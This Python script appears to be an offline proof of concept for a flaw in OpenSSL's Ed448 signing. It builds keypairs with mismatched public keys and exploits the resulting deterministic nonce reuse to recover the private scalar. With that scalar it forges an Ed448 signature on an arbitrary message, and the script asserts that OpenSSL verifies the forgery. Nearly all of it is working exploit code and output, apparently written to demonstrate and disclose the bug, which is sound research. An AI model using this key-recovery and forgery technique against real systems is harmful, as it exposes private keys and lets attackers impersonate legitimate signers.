#!/usr/bin/env python3
"""
Standalone offline PoC for OpenSSL Ed448 mismatched-pubkey private scalar recovery.

Constructs Ed448 EVP_PKEY keypairs via EVP_PKEY_fromdata(EVP_PKEY_KEYPAIR) with
both OSSL_PKEY_PARAM_PRIV_KEY ("priv") and OSSL_PKEY_PARAM_PUB_KEY ("pub"),
signs the same message under the genuine public key and under several mismatched
57-byte public keys (1-bit flip, identity point, order-2 point, non-canonical
0xff*57), verifies deterministic nonce reuse (R1 == R2) with s1 != s2, checks
EVP_PKEY_pairwise_check / EVP_PKEY_public_check, recovers the clamped secret
scalar a mod L, and forges a valid Ed448 signature on an arbitrary message.
"""
import ctypes
import hashlib


L = 2**446 - 0x8335DC163BB124B65129C96FDE933D8D723A70AADC873D6D54A7BB0D

OSSL_PARAM_OCTET_STRING = 5
EVP_PKEY_KEYPAIR = 0x03


class OSSL_PARAM(ctypes.Structure):
    _fields_ = [
        ("key", ctypes.c_char_p),
        ("data_type", ctypes.c_uint),
        ("data", ctypes.c_void_p),
        ("data_size", ctypes.c_size_t),
        ("return_size", ctypes.c_size_t),
    ]


lib = ctypes.CDLL("libcrypto.so.3")
lib.OpenSSL_version.argtypes = [ctypes.c_int]
lib.OpenSSL_version.restype = ctypes.c_char_p

lib.EVP_PKEY_CTX_new_from_name.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_char_p]
lib.EVP_PKEY_CTX_new_from_name.restype = ctypes.c_void_p
lib.EVP_PKEY_CTX_new_from_pkey.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_char_p]
lib.EVP_PKEY_CTX_new_from_pkey.restype = ctypes.c_void_p
lib.EVP_PKEY_CTX_free.argtypes = [ctypes.c_void_p]
lib.EVP_PKEY_free.argtypes = [ctypes.c_void_p]

lib.EVP_PKEY_fromdata_init.argtypes = [ctypes.c_void_p]
lib.EVP_PKEY_fromdata_init.restype = ctypes.c_int
lib.EVP_PKEY_fromdata.argtypes = [
    ctypes.c_void_p,
    ctypes.POINTER(ctypes.c_void_p),
    ctypes.c_int,
    ctypes.POINTER(OSSL_PARAM),
]
lib.EVP_PKEY_fromdata.restype = ctypes.c_int

lib.EVP_PKEY_get_raw_public_key.argtypes = [
    ctypes.c_void_p,
    ctypes.c_char_p,
    ctypes.POINTER(ctypes.c_size_t),
]
lib.EVP_PKEY_get_raw_public_key.restype = ctypes.c_int

lib.EVP_PKEY_public_check.argtypes = [ctypes.c_void_p]
lib.EVP_PKEY_public_check.restype = ctypes.c_int
lib.EVP_PKEY_private_check.argtypes = [ctypes.c_void_p]
lib.EVP_PKEY_private_check.restype = ctypes.c_int
lib.EVP_PKEY_pairwise_check.argtypes = [ctypes.c_void_p]
lib.EVP_PKEY_pairwise_check.restype = ctypes.c_int

lib.EVP_MD_CTX_new.restype = ctypes.c_void_p
lib.EVP_MD_CTX_free.argtypes = [ctypes.c_void_p]
lib.EVP_DigestSignInit_ex.argtypes = [
    ctypes.c_void_p, ctypes.c_void_p, ctypes.c_char_p,
    ctypes.c_void_p, ctypes.c_char_p, ctypes.c_void_p, ctypes.POINTER(OSSL_PARAM),
]
lib.EVP_DigestSignInit_ex.restype = ctypes.c_int
lib.EVP_DigestSign.argtypes = [
    ctypes.c_void_p, ctypes.c_char_p, ctypes.POINTER(ctypes.c_size_t),
    ctypes.c_char_p, ctypes.c_size_t,
]
lib.EVP_DigestSign.restype = ctypes.c_int

lib.EVP_DigestVerifyInit_ex.argtypes = [
    ctypes.c_void_p, ctypes.c_void_p, ctypes.c_char_p,
    ctypes.c_void_p, ctypes.c_char_p, ctypes.c_void_p, ctypes.POINTER(OSSL_PARAM),
]
lib.EVP_DigestVerifyInit_ex.restype = ctypes.c_int
lib.EVP_DigestVerify.argtypes = [
    ctypes.c_void_p, ctypes.c_char_p, ctypes.c_size_t,
    ctypes.c_char_p, ctypes.c_size_t,
]
lib.EVP_DigestVerify.restype = ctypes.c_int


def make_ed448_key(priv: bytes, pub: bytes | None = None):
    ctx = lib.EVP_PKEY_CTX_new_from_name(None, b"ED448", None)
    assert ctx
    assert lib.EVP_PKEY_fromdata_init(ctx) == 1
    priv_buf = ctypes.create_string_buffer(priv, len(priv))
    items = [OSSL_PARAM(b"priv", OSSL_PARAM_OCTET_STRING, ctypes.addressof(priv_buf), len(priv), 0)]
    pub_buf = None
    if pub is not None:
        pub_buf = ctypes.create_string_buffer(pub, len(pub))
        items.append(OSSL_PARAM(b"pub", OSSL_PARAM_OCTET_STRING, ctypes.addressof(pub_buf), len(pub), 0))
    items.append(OSSL_PARAM(None, 0, None, 0, 0))
    arr = (OSSL_PARAM * len(items))(*items)
    pkey = ctypes.c_void_p()
    rc = lib.EVP_PKEY_fromdata(ctx, ctypes.byref(pkey), EVP_PKEY_KEYPAIR, arr)
    lib.EVP_PKEY_CTX_free(ctx)
    return rc, pkey


def get_pub(pkey) -> bytes:
    buf = ctypes.create_string_buffer(57)
    n = ctypes.c_size_t(57)
    assert lib.EVP_PKEY_get_raw_public_key(pkey, buf, ctypes.byref(n)) == 1
    assert n.value == 57
    return buf.raw


def check_key(pkey):
    ctx = lib.EVP_PKEY_CTX_new_from_pkey(None, pkey, None)
    assert ctx
    pub_c = lib.EVP_PKEY_public_check(ctx)
    priv_c = lib.EVP_PKEY_private_check(ctx)
    pair_c = lib.EVP_PKEY_pairwise_check(ctx)
    lib.EVP_PKEY_CTX_free(ctx)
    return pub_c, priv_c, pair_c


def sign_ed448(pkey, msg: bytes, context: bytes | None = None):
    mctx = lib.EVP_MD_CTX_new()
    assert mctx
    params = None
    ctx_buf = None
    if context is not None:
        ctx_buf = ctypes.create_string_buffer(context, len(context))
        arr = (OSSL_PARAM * 2)(
            OSSL_PARAM(b"context-string", OSSL_PARAM_OCTET_STRING, ctypes.addressof(ctx_buf), len(context), 0),
            OSSL_PARAM(None, 0, None, 0, 0),
        )
        params = arr
    rc_i = lib.EVP_DigestSignInit_ex(mctx, None, None, None, None, pkey, params)
    if rc_i != 1:
        lib.EVP_MD_CTX_free(mctx)
        return rc_i, None
    sig = ctypes.create_string_buffer(114)
    slen = ctypes.c_size_t(114)
    rc_s = lib.EVP_DigestSign(mctx, sig, ctypes.byref(slen), msg, len(msg))
    lib.EVP_MD_CTX_free(mctx)
    return rc_s, sig.raw[:slen.value] if rc_s == 1 else None


def verify_ed448(pkey, sig: bytes, msg: bytes, context: bytes | None = None) -> int:
    mctx = lib.EVP_MD_CTX_new()
    assert mctx
    params = None
    ctx_buf = None
    if context is not None:
        ctx_buf = ctypes.create_string_buffer(context, len(context))
        arr = (OSSL_PARAM * 2)(
            OSSL_PARAM(b"context-string", OSSL_PARAM_OCTET_STRING, ctypes.addressof(ctx_buf), len(context), 0),
            OSSL_PARAM(None, 0, None, 0, 0),
        )
        params = arr
    assert lib.EVP_DigestVerifyInit_ex(mctx, None, None, None, None, pkey, params) == 1
    rc = lib.EVP_DigestVerify(mctx, sig, len(sig), msg, len(msg))
    lib.EVP_MD_CTX_free(mctx)
    return rc


def dom4(phflag: int, ctx: bytes) -> bytes:
    return b"SigEd448" + bytes([phflag, len(ctx)]) + ctx


def shake256(data: bytes, outlen: int = 114) -> bytes:
    return hashlib.shake_256(data).digest(outlen)


def clamped_scalar_from_seed(seed: bytes) -> int:
    h = bytearray(shake256(seed, 114))
    h[0] &= 0xFC
    h[55] |= 0x80
    h[56] = 0x00
    return int.from_bytes(h[:57], "little") % L


def challenge(R: bytes, pk: bytes, msg: bytes, phflag: int = 0, ctx: bytes = b"") -> int:
    return int.from_bytes(shake256(dom4(phflag, ctx) + R + pk + msg, 114), "little") % L


# Pure-Python Edwards448 (RFC 8032 Section 5.2) for forgery from recovered scalar a
P = 2**448 - 2**224 - 1
D = (-39081) % P
Bx = 224580040295924300187604334099896036246789641632564134246125461686950415467406032909029192869357953282578032075146446173674602635247710
By = 298819210078481492676017930443930673437544040154080242095928241372331506189835876003536878655418784733982303233503462500531545062832660


def ed_add(P1, P2):
    X1, Y1, Z1 = P1
    X2, Y2, Z2 = P2
    A = (Z1 * Z2) % P
    B = (A * A) % P
    C = (X1 * X2) % P
    Dp = (Y1 * Y2) % P
    E = (D * C * Dp) % P
    F = (B - E) % P
    G = (B + E) % P
    H = ((X1 + Y1) * (X2 + Y2)) % P
    X3 = (A * F * (H - C - Dp)) % P
    Y3 = (A * G * (Dp - C)) % P
    Z3 = (F * G) % P
    return (X3, Y3, Z3)


def ed_double(P1):
    X1, Y1, Z1 = P1
    B = pow(X1 + Y1, 2, P)
    C = (X1 * X1) % P
    Dp = (Y1 * Y1) % P
    E = (C + Dp) % P
    H = (Z1 * Z1) % P
    J = (E - 2 * H) % P
    X3 = ((B - E) * J) % P
    Y3 = (E * (C - Dp)) % P
    Z3 = (E * J) % P
    return (X3, Y3, Z3)


def ed_mul(k: int):
    R = (0, 1, 1)
    Q = (Bx, By, 1)
    while k:
        if k & 1:
            R = ed_add(R, Q)
        Q = ed_double(Q)
        k >>= 1
    return R


def ed_encode(Pt) -> bytes:
    X, Y, Z = Pt
    zi = pow(Z, P - 2, P)
    x = (X * zi) % P
    y = (Y * zi) % P
    out = bytearray(y.to_bytes(57, "little"))
    if x & 1:
        out[56] |= 0x80
    return bytes(out)


def main():
    print("openssl_version:", lib.OpenSSL_version(0).decode())
    seed = bytes(range(1, 58))
    msg = b"SHRINCS Ed448 mismatched-pubkey test message"
    ctx_bytes = b""

    rc_ref, pkey_ref = make_ed448_key(seed, None)
    assert rc_ref == 1
    pk_real = get_pub(pkey_ref)
    a_true = clamped_scalar_from_seed(seed)
    assert ed_encode(ed_mul(a_true)) == pk_real

    print("pk_real:", pk_real.hex())
    print("a_true_mod_L:", f"{a_true:0114x}")
    print("priv_only_checks (pub,priv,pair):", check_key(pkey_ref))

    rc_s0, sig_real = sign_ed448(pkey_ref, msg, None)
    assert rc_s0 == 1
    assert verify_ed448(pkey_ref, sig_real, msg, None) == 1
    R0 = sig_real[:57]
    s0 = int.from_bytes(sig_real[57:], "little")
    h0 = challenge(R0, pk_real, msg, 0, ctx_bytes)
    print("sig_real_R:", R0.hex())
    print("sig_real_verify:", verify_ed448(pkey_ref, sig_real, msg, None))

    # Build mismatched 57-byte public keys
    pk_1bit = bytes([pk_real[0] ^ 0x01]) + pk_real[1:]
    pk_identity = b"\x01" + b"\x00" * 56
    pk_order2 = ed_encode((0, P - 1, 1))
    pk_noncanon_ff = b"\xff" * 57

    cases = [
        ("1bit_flip", pk_1bit),
        ("identity_(0,1)", pk_identity),
        ("order2_(0,-1)", pk_order2),
        ("noncanon_0xff", pk_noncanon_ff),
    ]

    a_recovered_final = None
    for name, pk_bad in cases:
        rc_k, pkey_bad = make_ed448_key(seed, pk_bad)
        checks = check_key(pkey_bad) if rc_k == 1 else None
        rc_s, sig_bad = sign_ed448(pkey_bad, msg, None) if rc_k == 1 else (0, None)
        R_bad = sig_bad[:57]
        s_bad = int.from_bytes(sig_bad[57:], "little")
        h_bad = challenge(R_bad, pk_bad, msg, 0, ctx_bytes)
        r_eq = (R_bad == R0)
        s_eq = (s_bad == s0)
        a_rec = ((s0 - s_bad) * pow((h0 - h_bad) % L, L - 2, L)) % L
        ok_rec = (a_rec == a_true)
        ver_under_real = verify_ed448(pkey_ref, sig_bad, msg, None)
        print(
            f"case={name} fromdata_rc={rc_k} checks(pub,priv,pair)={checks} "
            f"sign_rc={rc_s} R_eq={r_eq} s_eq={s_eq} ver_under_real={ver_under_real} "
            f"a_rec_eq_a_true={ok_rec}"
        )
        assert rc_k == 1 and rc_s == 1 and r_eq and (not s_eq) and ok_rec
        assert ver_under_real == 0
        if a_recovered_final is None:
            a_recovered_final = a_rec
        lib.EVP_PKEY_free(pkey_bad)

    # Also test wrong-length pubkey (56 bytes) is rejected
    rc_short, pkey_short = make_ed448_key(seed, b"\x00" * 56)
    print(f"case=len56 fromdata_rc={rc_short}")
    assert rc_short <= 0

    # Forge a signature on an arbitrary message using only (a_recovered_final, pk_real)
    forged_msg = b"FORGED arbitrary message without knowing 57-byte seed"
    r_forge = int.from_bytes(shake256(b"attacker-nonce" + forged_msg, 114), "little") % L
    R_forge = ed_encode(ed_mul(r_forge))
    h_forge = challenge(R_forge, pk_real, forged_msg, 0, b"")
    s_forge = (r_forge + h_forge * a_recovered_final) % L
    sig_forge = R_forge + s_forge.to_bytes(57, "little")
    sig_forge_flipped = sig_forge[:-1] + bytes([sig_forge[-1] ^ 0x01])

    rc_vf = verify_ed448(pkey_ref, sig_forge, forged_msg, None)
    rc_vff = verify_ed448(pkey_ref, sig_forge_flipped, forged_msg, None)
    print(f"a_recovered: {a_recovered_final:0114x}")
    print(f"forged_sig: {sig_forge.hex()}")
    print(f"openssl_verify_forged={rc_vf} openssl_verify_forged_flipped={rc_vff}")
    assert rc_vf == 1 and rc_vff == 0

    # Also verify recovery from two distinct mismatched keys without any genuine signature
    rc_k1, pk1_evp = make_ed448_key(seed, pk_1bit)
    rc_k2, pk2_evp = make_ed448_key(seed, pk_identity)
    assert rc_k1 == 1 and rc_k2 == 1
    _, sg1 = sign_ed448(pk1_evp, msg, None)
    _, sg2 = sign_ed448(pk2_evp, msg, None)
    assert sg1[:57] == sg2[:57]
    h1 = challenge(sg1[:57], pk_1bit, msg, 0, b"")
    h2 = challenge(sg2[:57], pk_identity, msg, 0, b"")
    a_rec2 = ((int.from_bytes(sg1[57:], "little") - int.from_bytes(sg2[57:], "little"))
              * pow((h1 - h2) % L, L - 2, L)) % L
    print(f"two_mismatched_only R_eq={sg1[:57]==sg2[:57]} a_rec_eq_a_true={a_rec2==a_true}")
    assert a_rec2 == a_true
    lib.EVP_PKEY_free(pk1_evp)
    lib.EVP_PKEY_free(pk2_evp)
    lib.EVP_PKEY_free(pkey_ref)
    print("ALL ASSERTIONS PASSED")


if __name__ == "__main__":
    main()
